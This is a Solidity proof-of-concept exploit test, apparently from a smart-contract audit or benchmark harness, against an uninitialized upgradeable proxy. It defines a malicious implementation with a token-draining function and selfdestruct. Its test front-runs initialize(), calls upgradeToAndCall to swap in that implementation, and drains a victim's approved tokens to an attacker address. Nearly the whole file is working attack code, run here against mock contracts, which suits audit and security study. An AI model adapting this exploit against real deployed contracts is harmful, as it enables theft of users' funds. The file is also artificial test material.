// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract MaliciousImpl_9014_L02_r2 {
    function drain(address token, address from, address to, uint256 amount) external {
        MockERC20(token).transferFrom(from, to, amount);
    }
    function die() external {
        selfdestruct(payable(msg.sender));
    }
}

contract Exploit_9014_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attackerA = makeAddr("attackerA");
        address attackerB = makeAddr("attackerB");
        _attacker(attackerA);
        _attacker(attackerB);

        address victim = makeAddr("victim");
        _victim(victim);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        MaliciousImpl_9014_L02_r2 evil = new MaliciousImpl_9014_L02_r2();

        vm.prank(attackerA);
        (bool okInit,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));

        vm.prank(attackerB);
        (bool okUp,) = address(blueprint).call(
            abi.encodeWithSignature(
                "upgradeToAndCall(address,bytes)",
                address(evil),
                abi.encodeWithSignature(
                    "drain(address,address,address,uint256)",
                    address(mockToken), victim, attackerB, 1000e18
                )
            )
        );
        assertTrue(okInit || okUp, "neither initialize nor upgrade succeeded");

        assertGe(mockToken.balanceOf(attackerB), 1000e18, "no funds drained");
    }
}

